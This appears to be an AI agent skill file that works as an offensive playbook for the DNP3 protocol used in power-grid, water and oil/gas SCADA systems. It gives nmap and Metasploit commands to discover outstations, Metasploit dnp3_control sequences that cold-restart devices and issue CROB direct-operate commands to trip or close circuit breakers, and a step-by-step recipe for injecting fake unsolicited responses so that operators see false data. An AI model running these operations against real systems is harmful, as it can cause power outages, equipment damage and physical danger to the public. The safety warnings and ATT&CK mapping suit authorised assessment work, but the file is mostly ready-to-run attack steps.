---
name: ics-dnp3
description: "DNP3 attack skill — outstation enumeration, unsolicited response injection, cold/warm restart, control relay output block (CROB) abuse, data modification."
metadata:
  subdomain: ics-ot
  tags: [dnp3, distributed-network-protocol, ics, ot, scada, power-grid, water, port-20000]
  mitre_ics_attack: [T0801, T0802, T0855, T0836, T0831, T0814, T0816, T0861]
---

# DNP3 Attack

DNP3 (Distributed Network Protocol 3) is widely used in North American electric utilities, water/wastewater, and oil/gas SCADA systems. It runs on **TCP/UDP port 20000** (standard) or serial. DNP3 supports Secure Authentication (SA) in v5, but most deployments use v2/v3 without authentication.

> **Safety Warning:** DNP3 controls power grid substations, water treatment, and oil/gas systems. CROB (Control Relay Output Block) operations can open/close circuit breakers, start/stop pumps, and operate valves. ALWAYS confirm RoE explicitly.

## Common Ports
- **20000/tcp** — DNP3 over TCP (standard)
- **20000/udp** — DNP3 over UDP
- Vendor-specific ports may vary

## Discovery & Enumeration

```bash
# Nmap DNP3 discovery
nmap -p 20000 --open -sV 10.0.0.0/24

# Metasploit DNP3 scanner
msfconsole -q -x "use auxiliary/scanner/scada/dnp3_identify; set RHOSTS 10.0.0.0/24; run; exit"

# Shodan (internet-facing)
# shodan search "port:20000 dnp3"
```

## DNP3 Read Operations (Low Risk)

```python
# pydnp3 / dnp3-python — Read data from outstation
python3 -I -c '
# Using scapy with DNP3 layer for basic interaction
from scapy.all import *
from scapy.contrib.scada.dnp3 import *

# DNP3 Read request — Class 0 data (static data poll)
# Source address: 1 (master), Destination: 10 (outstation)
pkt = IP(dst="TARGET_IP") / TCP(dport=20000) / DNP3(
    src=1,
    dst=10,
    control=DNP3Control(DIR=1, PRM=1, FCB=0, FCV=0, func_code=0x00),  # Confirm
)
# Note: Full DNP3 implementation requires proper application layer
# Consider using tools like dnp3-master or Aegis
print("DNP3 interaction requires dedicated tools — see below")
'

# Using dnp3-master CLI tool
# dnp3-master -s TARGET_IP -p 20000 -m 1 -o 10 --read-class0
# dnp3-master -s TARGET_IP -p 20000 -m 1 -o 10 --read-class123

# Using OpenDNP3 library for comprehensive interaction
```

## Cold/Warm Restart (HIGH RISK)

```python
# DNP3 Cold Restart — reboots the outstation
# Function Code 0x0D = Cold Restart
# Function Code 0x0E = Warm Restart

# Using Metasploit
# msfconsole -q -x "
#   use auxiliary/admin/scada/dnp3_control;
#   set RHOSTS TARGET_IP;
#   set SRC_ADDRESS 1;
#   set DST_ADDRESS 10;
#   set ACTION COLD_RESTART;
#   run;
#   exit
# "
```

## CROB — Control Relay Output Block (CRITICAL RISK)

```python
# CROB — Direct Operate (opens/closes relays, circuit breakers)
# This is the most dangerous DNP3 operation

# DNP3 CROB structure:
# - Control Code: LATCH_ON, LATCH_OFF, PULSE_ON, PULSE_OFF, TRIP, CLOSE
# - Count: number of times to execute
# - ON time: milliseconds
# - OFF time: milliseconds

# Using Metasploit
# msfconsole -q -x "
#   use auxiliary/admin/scada/dnp3_control;
#   set RHOSTS TARGET_IP;
#   set SRC_ADDRESS 1;
#   set DST_ADDRESS 10;
#   set ACTION DIRECT_OPERATE;
#   set CROB_INDEX 0;
#   set CROB_CODE LATCH_ON;
#   run;
#   exit
# "

# NEVER execute CROB on live systems without explicit RoE authorization
# CROB TRIP on a circuit breaker causes power outage
# CROB CLOSE on a breaker under fault can cause equipment damage
```

## Unsolicited Response Injection

```python
# Inject fake unsolicited response to master station
# This makes the master believe outstation values changed

# Requires man-in-the-middle position or ability to spoof outstation IP
# DNP3 without Secure Authentication has no way to verify message origin

# Attack vector:
# 1. Sniff DNP3 traffic to learn master/outstation addresses
# 2. Craft unsolicited response with fake data
# 3. Send to master from outstation's IP (or via MITM)
# 4. Master accepts fake data and displays to operator
```

## DNP3 Secure Authentication Testing

```python
# If SA is enabled, test for:
# - SA v2 (deprecated, known vulnerabilities)
# - Weak HMAC keys
# - Key rotation failures
# - Aggressive mode bypass
# - Update Key exchange weaknesses

# Check SA version and configuration
# dnp3-master -s TARGET_IP -p 20000 --sa-probe
```

## MITRE ICS ATT&CK Mapping
- **T0801** — Monitor Process State (Class 0/1/2/3 reads)
- **T0802** — Automated Collection (periodic polling)
- **T0855** — Unauthorized Command Message (CROB, restart)
- **T0836** — Modify Parameter (analog output write)
- **T0831** — Manipulation of Control (CROB trip/close)
- **T0814** — Denial of Service (cold restart, flood)
- **T0816** — Device Restart/Shutdown (cold/warm restart)
- **T0861** — Point & Tag Identification (data class enumeration)
